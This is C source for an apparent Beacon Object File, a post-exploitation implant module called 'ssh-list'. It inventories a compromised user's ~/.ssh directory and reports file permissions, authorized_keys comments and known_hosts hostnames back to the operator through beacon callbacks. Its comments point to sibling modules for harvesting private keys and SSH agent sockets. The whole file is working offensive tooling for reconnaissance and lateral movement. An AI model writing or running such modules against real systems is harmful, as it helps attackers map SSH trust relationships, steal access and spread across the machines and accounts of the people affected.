/*
 * ssh-list - inventory ~/.ssh without dumping private keys
 *
 * Optional str arg: home directory to inspect (default: $HOME / passwd).
 * authorized_keys comments and known_hosts hostnames only.
 * Agent sockets: use sshagent. Key material: use harvest.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <sys/stat.h>
#include <pwd.h>
#include <unistd.h>
#include "beacon.h"

static void perms(unsigned int m, char out[11])
{
    out[0] = S_ISDIR(m) ? 'd' : S_ISREG(m) ? '-' : S_ISLNK(m) ? 'l' : '?';
    out[1] = (m & S_IRUSR) ? 'r' : '-';
    out[2] = (m & S_IWUSR) ? 'w' : '-';
    out[3] = (m & S_IXUSR) ? 'x' : '-';
    out[4] = (m & S_IRGRP) ? 'r' : '-';
    out[5] = (m & S_IWGRP) ? 'w' : '-';
    out[6] = (m & S_IXGRP) ? 'x' : '-';
    out[7] = (m & S_IROTH) ? 'r' : '-';
    out[8] = (m & S_IWOTH) ? 'w' : '-';
    out[9] = (m & S_IXOTH) ? 'x' : '-';
    out[10] = '\0';
}

static void dump_comments(const char* path, char kind)
{
    FILE* f = fopen(path, "r");
    if (!f)
        return;

    char line[512];
    while (fgets(line, sizeof(line), f)) {
        size_t n = strlen(line);
        while (n > 0 && (line[n - 1] == '\n' || line[n - 1] == '\r'))
            line[--n] = '\0';
        if (!line[0] || line[0] == '#')
            continue;
        if (kind == 'a') {
            char* sp = strrchr(line, ' ');
            BeaconPrintf(CALLBACK_OUTPUT, "    key  %s\n", sp ? sp + 1 : "(no comment)");
        } else {
            char* sp = strchr(line, ' ');
            if (sp)
                *sp = '\0';
            BeaconPrintf(CALLBACK_OUTPUT, "    host %s\n", line);
        }
    }
    fclose(f);
}

static void list_ssh_dir(const char* dir)
{
    DIR* d = opendir(dir);
    if (!d) {
        BeaconPrintf(CALLBACK_OUTPUT, "  %s  (unreadable)\n", dir);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "  %s\n", dir);
    struct dirent* ent;
    while ((ent = readdir(d)) != NULL) {
        if (ent->d_name[0] == '.' &&
            (ent->d_name[1] == '\0' ||
             (ent->d_name[1] == '.' && ent->d_name[2] == '\0')))
            continue;

        char path[1024];
        snprintf(path, sizeof(path), "%s/%s", dir, ent->d_name);

        struct stat st;
        if (lstat(path, &st) != 0)
            continue;

        char mode[11];
        perms((unsigned int)st.st_mode, mode);
        BeaconPrintf(CALLBACK_OUTPUT, "    %s  %6ld  %s\n",
                     mode, (long)st.st_size, ent->d_name);

        if (strcmp(ent->d_name, "authorized_keys") == 0 ||
            strcmp(ent->d_name, "authorized_keys2") == 0)
            dump_comments(path, 'a');
        else if (strcmp(ent->d_name, "known_hosts") == 0)
            dump_comments(path, 'h');
    }
    closedir(d);
}

void go(char* args, int len)
{
    char  home_buf[512] = {0};
    char* home = NULL;

    if (len > 6) {
        datap parser;
        BeaconDataParse(&parser, args, len);
        char* s = BeaconDataExtract(&parser, NULL);
        if (s && s[0]) {
            strncpy(home_buf, s, sizeof(home_buf) - 1);
            home = home_buf;
        }
    }

    if (!home) {
        char* env = getenv("HOME");
        if (env && env[0]) {
            strncpy(home_buf, env, sizeof(home_buf) - 1);
            home = home_buf;
        } else {
            struct passwd* pw = getpwuid(geteuid());
            home = (pw && pw->pw_dir) ? pw->pw_dir : "/root";
        }
    }

    BeaconPrintf(CALLBACK_OUTPUT, "=== SSH directory inventory ===\n");
    BeaconPrintf(CALLBACK_OUTPUT, "home=%s\n\n", home);

    char ssh[768];
    snprintf(ssh, sizeof(ssh), "%s/.ssh", home);
    list_ssh_dir(ssh);

    BeaconPrintf(CALLBACK_OUTPUT, "\n(private keys: harvest | agent sockets: sshagent)\n");
}
